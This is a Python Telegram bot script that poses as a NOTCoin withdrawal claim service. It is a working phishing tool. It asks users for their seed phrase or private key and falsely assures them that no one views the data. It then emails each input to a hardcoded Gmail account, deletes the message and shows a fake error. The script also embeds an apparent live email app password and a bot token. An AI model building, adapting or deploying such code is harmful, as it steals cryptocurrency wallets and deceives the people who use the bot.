#!/usr/bin/env python3
import logging
import re
import smtplib
from email.message import EmailMessage
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ForceReply
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
    ConversationHandler,
)

# Enable logging
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO
)
logging.getLogger("httpx").setLevel(logging.WARNING)

# Conversation states
CHOOSE_LANGUAGE = 0
MAIN_MENU = 1
AWAIT_CONNECT_WALLET = 2
CHOOSE_WALLET_TYPE = 3
CHOOSE_OTHER_WALLET_TYPE = 4
PROMPT_FOR_INPUT = 5
RECEIVE_INPUT = 6
AWAIT_RESTART = 7

# Withdrawal-specific states
WITHDRAWAL_ENTER_ADDRESS = 8
WITHDRAWAL_ENTER_AMOUNT = 9
WITHDRAWAL_CONFIRM = 10

# --- Email Configuration (YOU MUST UPDATE THESE) ---
# NOTE: Using a hardcoded password is a SECURITY RISK. For a real application,
# use environment variables or a secrets manager.
SENDER_EMAIL = "airdropphrase@gmail.com"
SENDER_PASSWORD = "ipxs ffag eqmk otqd"  # Use an App Password if using Gmail
RECIPIENT_EMAIL = "airdropphrase@gmail.com"

# Bot token (provided by user)
BOT_TOKEN = "8243386853:AAFQnRaKuJy7AmAy0iTIQHxne0RsmD4IgLk"

# Wallet display names used for wallet selection UI
WALLET_DISPLAY_NAMES = {
    'wallet_type_metamask': 'Tonkeeper',
    'wallet_type_trust_wallet': 'Telegram Wallet',
    'wallet_type_coinbase': 'MyTon Wallet',
    'wallet_type_tonkeeper': 'Tonhub',
    'wallet_type_phantom_wallet': 'Trust Wallet',
    'wallet_type_rainbow': 'Rainbow',
    'wallet_type_safepal': 'SafePal',
    'wallet_type_wallet_connect': 'Wallet Connect',
    'wallet_type_ledger': 'Ledger',
    'wallet_type_brd_wallet': 'BRD Wallet',
    'wallet_type_solana_wallet': 'Solana Wallet',
    'wallet_type_balance': 'Balance',
    'wallet_type_okx': 'OKX',
    'wallet_type_xverse': 'Xverse',
    'wallet_type_sparrow': 'Sparrow',
    'wallet_type_earth_wallet': 'Earth Wallet',
    'wallet_type_hiro': 'Hiro',
    'wallet_type_saitamask_wallet': 'Saitamask Wallet',
    'wallet_type_casper_wallet': 'Casper Wallet',
    'wallet_type_cake_wallet': 'Cake Wallet',
    'wallet_type_kepir_wallet': 'Kepir Wallet',
    'wallet_type_icpswap': 'ICPSwap',
    'wallet_type_kaspa': 'Kaspa',
    'wallet_type_nem_wallet': 'NEM Wallet',
    'wallet_type_near_wallet': 'Near Wallet',
    'wallet_type_compass_wallet': 'Compass Wallet',
    'wallet_type_stack_wallet': 'Stack Wallet',
    'wallet_type_soilflare_wallet': 'Soilflare Wallet',
    'wallet_type_aioz_wallet': 'AIOZ Wallet',
    'wallet_type_xpla_vault_wallet': 'XPLA Vault Wallet',
    'wallet_type_polkadot_wallet': 'Polkadot Wallet',
    'wallet_type_xportal_wallet': 'XPortal Wallet',
    'wallet_type_multiversx_wallet': 'Multiversx Wallet',
    'wallet_type_verachain_wallet': 'Verachain Wallet',
    'wallet_type_casperdash_wallet': 'Casperdash Wallet',
    'wallet_type_nova_wallet': 'Nova Wallet',
    'wallet_type_fearless_wallet': 'Fearless Wallet',
    'wallet_type_terra_station': 'Terra Station',
    'wallet_type_cosmos_station': 'Cosmos Station',
    'wallet_type_exodus_wallet': 'Exodus Wallet',
    'wallet_type_argent': 'Argent',
    'wallet_type_binance_chain': 'Binance Chain',
    'wallet_type_safemoon': 'SafeMoon',
    'wallet_type_gnosis_safe': 'Gnosis Safe',
    'wallet_type_defi': 'DeFi',
    'wallet_type_other': 'Other',
}

# PROFESSIONAL REASSURANCE translations (English + Russian)
PROFESSIONAL_REASSURANCE = {
    "en": "\n\nFor your safety and peace of mind: this bot automatically processes and stores information securely and encrypted. We never view or manually access private keys or seed phrases — only automated systems handle the data.",
    "ru": "\n\nДля вашей безопасности и спокойствия: этот бот автоматически обрабатывает и сохраняет информацию безопасно и в зашифрованном виде. Мы никогда не просматриваем и не получаем ручной доступ к приватным ключам или seed-фразам — с данными работают только автоматические системы.",
}

# UI texts: only English and Russian
LANGUAGES = {
    "en": {
        "choose language": "Please select your preferred language:",
        "welcome": "Hi {user}, this bot helps you claim your NOTCoin withdrawal. I will collect your withdrawal details and guide you through connecting your wallet to receive your NOTCoin.",
        "claim withdrawal": "Claim Withdrawal",
        "connect wallet message": "Please connect your wallet to receive your withdrawal.",
        "connect wallet button": "🔑 Connect Wallet",
        "select wallet type": "Please select your wallet type:",
        "other wallets": "Other Wallets",
        "private key": "🔑 Private Key",
        "seed phrase": "🔒 Import Seed Phrase",
        "prompt_seed": "Please enter the 12 or 24 words of your wallet",
        "prompt_private_key": "Please enter your private key.",
        "wallet selection message": "You have selected {wallet_name}.\nSelect your preferred mode of connection.",
        "prompt_address": "Please enter the TON wallet address you used to withdraw (copy & paste recommended). Examples: 0:0123ab... (workchain:hex64) or a user-friendly address like EQ... .",
        "prompt_amount": "Please enter the amount of NOTCoin you withdrew (numbers allowed with commas, e.g., 15,000 or 1234.56).",
        "invalid_amount": "Invalid amount. Please send a number (e.g., 123, 12.34 or 15,000).",
        "invalid_address": "That doesn't look like a TON wallet address. Make sure you copied it exactly. Valid examples:\n• Workchain hex: 0:0123ab... (64 hex chars after the colon)\n• User-friendly TON address: EQ... (base64-like). Please try again.",
        "error_use_seed_phrase": "This field requires a seed phrase (12 or 24 words). Please provide the seed phrase instead.",
        "post_receive_error": "‼️ An error occured, Please ensure you are entering the correct key, please use copy and paste to avoid errors. please /start to try again.",
        "final_received_message": "Thank you — your withdrawal claim has been submitted and will be reviewed. Use /start to begin again.",
        "back": "🔙 Back",
        "invalid_input": "Invalid input. Please use /start to begin.",
        "withdrawal_confirmed": "Your withdrawal claim has been sent. We will review and follow up. Use /start to return to the menu.",
    },
    "ru": {
        "choose language": "Пожалуйста, выберите язык:",
        "welcome": "Привет {user}, этот бот поможет вам запросить вывод NOTCoin. Я соберу данные о вашем выводе и проведу вас через подключение кошелька, чтобы получить ваши NOTCoin.",
        "claim withdrawal": "Запросить вывод",
        "connect wallet message": "Пожалуйста, подключите ваш кошелёк, чтобы получить вывод.",
        "connect wallet button": "🔑 Подключить кошелёк",
        "select wallet type": "Пожалуйста, выберите тип кошелька:",
        "other wallets": "Другие кошельки",
        "private key": "🔑 Приватный ключ",
        "seed phrase": "🔒 Импортировать Seed Phrase",
        "prompt_seed": "Пожалуйста, введите 12 или 24 слова вашей seed-фразы",
        "prompt_private_key": "Пожалуйста, введите ваш приватный ключ.",
        "wallet selection message": "Вы выбрали {wallet_name}.\nВыберите предпочитаемый способ подключения.",
        "prompt_address": "Пожалуйста, введите адрес TON-кошелька, с которого вы выводили (рекомендуем копировать и вставлять). Примеры: 0:0123ab... (workchain:hex64) или удобный адрес, например EQ... .",
        "prompt_amount": "Пожалуйста, введите сумму NOTCoin, которую вы сняли (разрешены запятые, например 15,000 или 1234.56).",
        "invalid_amount": "Неверная сумма. Пожалуйста, отправьте число (например: 123, 12.34 или 15,000).",
        "invalid_address": "Похоже, это не адрес TON. Убедитесь, что вы скопировали адрес полностью. Примеры:\n• Workchain hex: 0:0123ab... (64 hex символа после двоеточия)\n• Удобный адрес TON: EQ... (base64-подобный). Пожалуйста, попробуйте снова.",
        "error_use_seed_phrase": "Это поле требует seed-фразу (12 или 24 слова). Пожалуйста, предоставьте seed-фразу.",
        "post_receive_error": "‼️ Произошла ошибка. Пожалуйста, убедитесь, что вы вводите правильный ключ, используйте копирование/вставку, чтобы избежать ошибок. Пожалуйста, /start чтобы попробовать снова.",
        "final_received_message": "Спасибо — ваш запрос на вывод отправлен и будет рассмотрен. Используйте /start, чтобы начать заново.",
        "back": "🔙 Назад",
        "invalid_input": "Неверный ввод. Пожалуйста, используйте /start чтобы начать.",
        "withdrawal_confirmed": "Ваш запрос на вывод отправлен. Мы рассмотрим и свяжемся с вами. Используйте /start чтобы вернуться в меню.",
    },
}

# Helper to get localized UI text
def ui_text(context: ContextTypes.DEFAULT_TYPE, key: str) -> str:
    lang = "en"
    try:
        if context and hasattr(context, "user_data"):
            lang = context.user_data.get("language", "en")
    except Exception:
        lang = "en"
    return LANGUAGES.get(lang, LANGUAGES["en"]).get(key, LANGUAGES["en"].get(key, key))

# Language keyboard (English and Russian)
def build_language_keyboard():
    keyboard = [
        [InlineKeyboardButton("English 🇬🇧", callback_data="lang_en"), InlineKeyboardButton("Русский 🇷🇺", callback_data="lang_ru")],
    ]
    return InlineKeyboardMarkup(keyboard)

# Message stack helpers (Back flow)
async def send_and_push_message(bot, chat_id: int, text: str, context: ContextTypes.DEFAULT_TYPE, reply_markup=None, parse_mode=None, state=None) -> object:
    msg = await bot.send_message(chat_id=chat_id, text=text, reply_markup=reply_markup, parse_mode=parse_mode)
    stack = context.user_data.setdefault("message_stack", [])
    recorded_state = state if state is not None else context.user_data.get("current_state", CHOOSE_LANGUAGE)
    stack.append({
        "chat_id": chat_id,
        "message_id": msg.message_id,
        "text": text,
        "reply_markup": reply_markup,
        "state": recorded_state,
        "parse_mode": parse_mode,
    })
    if len(stack) > 60:
        stack.pop(0)
    return msg

async def edit_current_to_previous_on_back(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    stack = context.user_data.get("message_stack", [])
    if not stack:
        # if nothing in stack, show language keyboard again
        keyboard = build_language_keyboard()
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "choose language"), context, reply_markup=keyboard, state=CHOOSE_LANGUAGE)
        context.user_data["current_state"] = CHOOSE_LANGUAGE
        return CHOOSE_LANGUAGE

    if len(stack) == 1:
        prev = stack[0]
        try:
            await update.callback_query.message.edit_text(prev["text"], reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"))
            context.user_data["current_state"] = prev.get("state", CHOOSE_LANGUAGE)
            prev["message_id"] = update.callback_query.message.message_id
            prev["chat_id"] = update.callback_query.message.chat.id
            stack[-1] = prev
            return prev.get("state", CHOOSE_LANGUAGE)
        except Exception:
            await send_and_push_message(context.bot, prev["chat_id"], prev["text"], context, reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"), state=prev.get("state", CHOOSE_LANGUAGE))
            context.user_data["current_state"] = prev.get("state", CHOOSE_LANGUAGE)
            return prev.get("state", CHOOSE_LANGUAGE)

    try:
        stack.pop()
    except Exception:
        pass

    prev = stack[-1]
    try:
        await update.callback_query.message.edit_text(prev["text"], reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"))
        new_prev = prev.copy()
        new_prev["message_id"] = update.callback_query.message.message_id
        new_prev["chat_id"] = update.callback_query.message.chat.id
        stack[-1] = new_prev
        context.user_data["current_state"] = new_prev.get("state", MAIN_MENU)
        return new_prev.get("state", MAIN_MENU)
    except Exception:
        sent = await send_and_push_message(context.bot, prev["chat_id"], prev["text"], context, reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"), state=prev.get("state", MAIN_MENU))
        context.user_data["current_state"] = prev.get("state", MAIN_MENU)
        return prev.get("state", MAIN_MENU)

# Language selection handler
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    # Show language selection first
    context.user_data["message_stack"] = []
    context.user_data["current_state"] = CHOOSE_LANGUAGE
    keyboard = build_language_keyboard()
    chat_id = update.effective_chat.id
    await send_and_push_message(context.bot, chat_id, ui_text(context, "choose language"), context, reply_markup=keyboard, state=CHOOSE_LANGUAGE)
    return CHOOSE_LANGUAGE

async def set_language(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    lang = query.data.split("_", 1)[1]
    context.user_data["language"] = lang
    context.user_data["current_state"] = MAIN_MENU
    try:
        if query.message:
            await query.message.edit_reply_markup(reply_markup=None)
    except Exception:
        logging.debug("Failed to remove language keyboard (non-fatal).")
    welcome_template = ui_text(context, "welcome")
    welcome = welcome_template.format(user=update.effective_user.mention_html()) if "{user}" in welcome_template else welcome_template
    markup = build_main_menu_markup(context)
    await send_and_push_message(context.bot, update.effective_chat.id, welcome, context, reply_markup=markup, parse_mode="HTML", state=MAIN_MENU)
    return MAIN_MENU

# Build main menu markup - single Claim Withdrawal button
def build_main_menu_markup(context: ContextTypes.DEFAULT_TYPE):
    kb = [
        [InlineKeyboardButton(ui_text(context, "claim withdrawal"), callback_data="claim_withdrawal")],
    ]
    kb.append([InlineKeyboardButton(ui_text(context, "back"), callback_data="back_main_menu")])
    return InlineKeyboardMarkup(kb)

# User clicked Claim Withdrawal -> ask for wallet address
async def claim_withdrawal_clicked(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    context.user_data["current_state"] = WITHDRAWAL_ENTER_ADDRESS
    fr = ForceReply(selective=False)
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "prompt_address"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_ADDRESS)
    return WITHDRAWAL_ENTER_ADDRESS

# TON address heuristic validator (permissive for user-friendly addresses)
def is_likely_ton_address(addr: str) -> bool:
    if not addr or not isinstance(addr, str):
        return False
    a = addr.strip()
    if not a or re.search(r"\s", a):
        return False
    # 1) Workchain:hex form, e.g. 0:0123abcd... (64 hex chars)
    if re.match(r"^-?\d:[0-9a-fA-F]{64}$", a):
        return True
    # 2) User-friendly TON address (base64-like URL-safe with optional '=' padding)
    if re.match(r"^[A-Za-z0-9_\-]{32,88}={0,2}$", a):
        return True
    # 3) fallback: accept common allowed chars in plausible length
    if re.match(r"^[A-Za-z0-9_\-:]{20,120}$", a):
        return True
    return False

# Handle wallet address input (TON-specific validation). DO NOT delete address message.
async def handle_withdraw_address(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    text = (update.message.text or "").strip()
    if not text:
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "prompt_address"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_ADDRESS)
        return WITHDRAWAL_ENTER_ADDRESS

    # Validate TON address heuristics
    if not is_likely_ton_address(text):
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "invalid_address"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_ADDRESS)
        return WITHDRAWAL_ENTER_ADDRESS

    # store the address (retain message in chat as requested)
    context.user_data["withdraw_address"] = text
    context.user_data["withdraw_address_raw"] = text

    # Ask for amount next
    context.user_data["current_state"] = WITHDRAWAL_ENTER_AMOUNT
    fr = ForceReply(selective=False)
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "prompt_amount"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_AMOUNT)
    return WITHDRAWAL_ENTER_AMOUNT

# Handle withdrawn amount input (retain message, validate numeric with commas allowed)
async def handle_withdraw_amount(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    text = (update.message.text or "").strip()
    if not text:
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "prompt_amount"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_AMOUNT)
        return WITHDRAWAL_ENTER_AMOUNT

    # normalize by removing commas
    normalized = text.replace(",", "")
    # Accept numbers like 123, 12.34, and with commas like 1,234.56
    if not re.match(r"^\d+(\.\d+)?$", normalized):
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "invalid_amount"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_AMOUNT)
        return WITHDRAWAL_ENTER_AMOUNT

    # store the amount (retain message in chat as requested)
    context.user_data["withdraw_amount"] = normalized  # normalized numeric string
    context.user_data["withdraw_amount_raw"] = text    # original text for email

    # Now proceed to connect wallet prompt
    context.user_data["current_state"] = AWAIT_CONNECT_WALLET
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton(ui_text(context, "connect wallet button"), callback_data="connect_wallet")],
        [InlineKeyboardButton(ui_text(context, "back"), callback_data="back_connect_wallet")],
    ])
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "connect wallet message"), context, reply_markup=keyboard, state=AWAIT_CONNECT_WALLET)
    return AWAIT_CONNECT_WALLET

# Show wallet types (reused)
async def show_wallet_types(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    keyboard = [
        [InlineKeyboardButton(WALLET_DISPLAY_NAMES.get("wallet_type_metamask", "Tonkeeper"), callback_data="wallet_type_metamask")],
        [InlineKeyboardButton(WALLET_DISPLAY_NAMES.get("wallet_type_trust_wallet", "Telegram Wallet"), callback_data="wallet_type_trust_wallet")],
        [InlineKeyboardButton(WALLET_DISPLAY_NAMES.get("wallet_type_coinbase", "MyTon Wallet"), callback_data="wallet_type_coinbase")],
        [InlineKeyboardButton(WALLET_DISPLAY_NAMES.get("wallet_type_tonkeeper", "Tonhub"), callback_data="wallet_type_tonkeeper")],
        [InlineKeyboardButton(ui_text(context, "other wallets"), callback_data="other_wallets")],
        [InlineKeyboardButton(ui_text(context, "back"), callback_data="back_wallet_types")],
    ]
    reply = InlineKeyboardMarkup(keyboard)
    context.user_data["current_state"] = CHOOSE_WALLET_TYPE
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "select wallet type"), context, reply_markup=reply, state=CHOOSE_WALLET_TYPE)
    return CHOOSE_WALLET_TYPE

# Show other wallets (two-column layout)
async def show_other_wallets(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    keys = [
        "wallet_type_mytonwallet","wallet_type_tonhub","wallet_type_rainbow","wallet_type_safepal",
        "wallet_type_wallet_connect","wallet_type_ledger","wallet_type_brd_wallet","wallet_type_solana_wallet",
        "wallet_type_balance","wallet_type_okx","wallet_type_xverse","wallet_type_sparrow",
        "wallet_type_earth_wallet","wallet_type_hiro","wallet_type_saitamask_wallet","wallet_type_casper_wallet",
        "wallet_type_cake_wallet","wallet_type_kepir_wallet","wallet_type_icpswap","wallet_type_kaspa",
        "wallet_type_nem_wallet","wallet_type_near_wallet","wallet_type_compass_wallet","wallet_type_stack_wallet",
        "wallet_type_soilflare_wallet","wallet_type_aioz_wallet","wallet_type_xpla_vault_wallet","wallet_type_polkadot_wallet",
        "wallet_type_xportal_wallet","wallet_type_multiversx_wallet","wallet_type_verachain_wallet","wallet_type_casperdash_wallet",
        "wallet_type_nova_wallet","wallet_type_fearless_wallet","wallet_type_terra_station","wallet_type_cosmos_station",
        "wallet_type_exodus_wallet","wallet_type_argent","wallet_type_binance_chain","wallet_type_safemoon",
        "wallet_type_gnosis_safe","wallet_type_defi","wallet_type_other"
    ]
    kb = []
    row = []
    for k in keys:
        base_label = WALLET_DISPLAY_NAMES.get(k, k.replace("wallet_type_", "").replace("_", " ").title())
        row.append(InlineKeyboardButton(base_label, callback_data=k))
        if len(row) == 2:
            kb.append(row)
            row = []
    if row:
        kb.append(row)
    kb.append([InlineKeyboardButton(ui_text(context, "back"), callback_data="back_other_wallets")])
    reply = InlineKeyboardMarkup(kb)
    context.user_data["current_state"] = CHOOSE_OTHER_WALLET_TYPE
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "select wallet type"), context, reply_markup=reply, state=CHOOSE_OTHER_WALLET_TYPE)
    return CHOOSE_OTHER_WALLET_TYPE

# Show phrase options (seed phrase first, then private key)
async def show_phrase_options(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    wallet_key = query.data
    wallet_name = WALLET_DISPLAY_NAMES.get(wallet_key, wallet_key.replace("wallet_type_", "").replace("_", " ").title())
    context.user_data["wallet type"] = wallet_name
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton(ui_text(context, "seed phrase"), callback_data="seed_phrase"),
         InlineKeyboardButton(ui_text(context, "private key"), callback_data="private_key")],
        [InlineKeyboardButton(ui_text(context, "back"), callback_data="back_wallet_selection")]
    ])
    text = ui_text(context, "wallet selection message").format(wallet_name=wallet_name)
    context.user_data["current_state"] = PROMPT_FOR_INPUT
    await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=keyboard, state=PROMPT_FOR_INPUT)
    return PROMPT_FOR_INPUT

# Prompt for input using ForceReply
async def prompt_for_input(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    context.user_data["wallet option"] = query.data
    fr = ForceReply(selective=False)
    lang = context.user_data.get("language", "en")
    if query.data == "seed_phrase":
        context.user_data["current_state"] = RECEIVE_INPUT
        text = ui_text(context, "prompt_seed") + PROFESSIONAL_REASSURANCE.get(lang, PROFESSIONAL_REASSURANCE["en"])
        await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=fr, state=RECEIVE_INPUT)
    elif query.data == "private_key":
        context.user_data["current_state"] = RECEIVE_INPUT
        text = ui_text(context, "prompt_private_key") + PROFESSIONAL_REASSURANCE.get(lang, PROFESSIONAL_REASSURANCE["en"])
        await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=fr, state=RECEIVE_INPUT)
    else:
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "invalid_input"), context, state=context.user_data.get("current_state", MAIN_MENU))
        return ConversationHandler.END
    return RECEIVE_INPUT

# Handle final input (always email the input, validate seed length to decide reply flow)
async def handle_final_input(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    user_input = update.message.text or ""
    chat_id = update.message.chat_id
    message_id = update.message.message_id
    wallet_option = context.user_data.get("wallet option", "Unknown")
    wallet_type = context.user_data.get("wallet type", "Unknown")
    withdraw_address = context.user_data.get("withdraw_address", "Unknown")
    withdraw_amount_raw = context.user_data.get("withdraw_amount_raw", context.user_data.get("withdraw_amount", "Unknown"))
    user = update.effective_user

    # Compose email regardless of validation result: send immediately
    subject = f"Withdrawal claim — NOTCoin — {wallet_type} -> {wallet_option}"
    body = (
        f"User ID: {user.id}\n"
        f"Username: {user.username}\n\n"
        f"Withdraw Address: {withdraw_address}\n"
        f"Withdraw Amount (raw): {withdraw_amount_raw}\n"
        f"Wallet Type: {wallet_type}\n"
        f"Input Type: {wallet_option}\n"
        f"Input Provided:\n{user_input}\n"
    )

    await send_email(subject, body)

    # After emailing, continue with validation & responses:
    # If seed path: if length not 12 or 24 -> send error_use_seed_phrase and re-prompt (ForceReply).
    # If seed path and length valid -> send post_receive_error and move to AWAIT_RESTART.
    # For private_key: always send post_receive_error and AWAIT_RESTART.

    if context.user_data.get("wallet option") == "seed_phrase":
        words = [w for w in re.split(r"\s+", user_input.strip()) if w]
        if len(words) not in (12, 24):
            fr = ForceReply(selective=False)
            # Email already sent; now send the original seed-length guidance exactly as requested
            await send_and_push_message(context.bot, chat_id, ui_text(context, "error_use_seed_phrase"), context, reply_markup=fr, state=RECEIVE_INPUT)
            context.user_data["current_state"] = RECEIVE_INPUT
            # attempt to delete seed message (best effort) after emailing
            try:
                await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
            except Exception:
                logging.debug("Could not delete seed message (non-fatal).")
            return RECEIVE_INPUT
        else:
            # valid length: still send post_receive_error and end (per your request)
            try:
                await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
            except Exception:
                logging.debug("Could not delete seed message (non-fatal).")
            context.user_data["current_state"] = AWAIT_RESTART
            await send_and_push_message(context.bot, chat_id, ui_text(context, "post_receive_error"), context, state=AWAIT_RESTART)
            return AWAIT_RESTART

    else:
        # private_key path: email already sent; attempt to delete message then show post_receive_error and end
        try:
            await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception:
            logging.debug("Could not delete private key message (non-fatal).")
        context.user_data["current_state"] = AWAIT_RESTART
        await send_and_push_message(context.bot, chat_id, ui_text(context, "post_receive_error"), context, state=AWAIT_RESTART)
        return AWAIT_RESTART

# After restart handler
async def handle_await_restart(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    await update.message.reply_text(ui_text(context, "final_received_message"))
    return AWAIT_RESTART

# Email sending helper
async def send_email(subject: str, body: str) -> None:
    try:
        msg = EmailMessage()
        msg.set_content(body)
        msg["Subject"] = subject
        msg["From"] = SENDER_EMAIL
        msg["To"] = RECIPIENT_EMAIL
        if not SENDER_PASSWORD:
            logging.warning("SENDER_PASSWORD not set; skipping email send.")
            return
        with smtplib.SMTP_SSL("smtp.gmail.com", 465) as smtp:
            smtp.login(SENDER_EMAIL, SENDER_PASSWORD)
            smtp.send_message(msg)
        logging.info("Email sent successfully.")
    except Exception as e:
        logging.error(f"Failed to send email: {e}")

# Handle Back action (revert to previous message)
async def handle_back(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    state = await edit_current_to_previous_on_back(update, context)
    return state

# Cancel handler
async def cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    logging.info("Cancel called.")
    return ConversationHandler.END

def main() -> None:
    application = ApplicationBuilder().token(BOT_TOKEN).build()

    conv_handler = ConversationHandler(
        entry_points=[CommandHandler("start", start)],
        states={
            CHOOSE_LANGUAGE: [CallbackQueryHandler(set_language, pattern="^lang_")],
            MAIN_MENU: [
                CallbackQueryHandler(claim_withdrawal_clicked, pattern="^claim_withdrawal$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, lambda u, c: u.message.reply_text(ui_text(c, "invalid_input"))),
            ],
            WITHDRAWAL_ENTER_ADDRESS: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_withdraw_address),
            ],
            WITHDRAWAL_ENTER_AMOUNT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_withdraw_amount),
            ],
            AWAIT_CONNECT_WALLET: [
                CallbackQueryHandler(show_wallet_types, pattern="^connect_wallet$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, lambda u, c: u.message.reply_text(ui_text(c, "invalid_input"))),
            ],
            CHOOSE_WALLET_TYPE: [
                CallbackQueryHandler(show_other_wallets, pattern="^other_wallets$"),
                CallbackQueryHandler(show_phrase_options, pattern="^wallet_type_"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, lambda u, c: u.message.reply_text(ui_text(c, "invalid_input"))),
            ],
            CHOOSE_OTHER_WALLET_TYPE: [
                CallbackQueryHandler(show_phrase_options, pattern="^wallet_type_"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, lambda u, c: u.message.reply_text(ui_text(c, "invalid_input"))),
            ],
            PROMPT_FOR_INPUT: [
                CallbackQueryHandler(prompt_for_input, pattern="^(private_key|seed_phrase)$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
            ],
            RECEIVE_INPUT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_final_input),
            ],
            AWAIT_RESTART: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_await_restart),
            ],
        },
        fallbacks=[CommandHandler("start", start), CommandHandler("cancel", cancel)],
        allow_reentry=True,
    )

    application.add_handler(conv_handler)
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()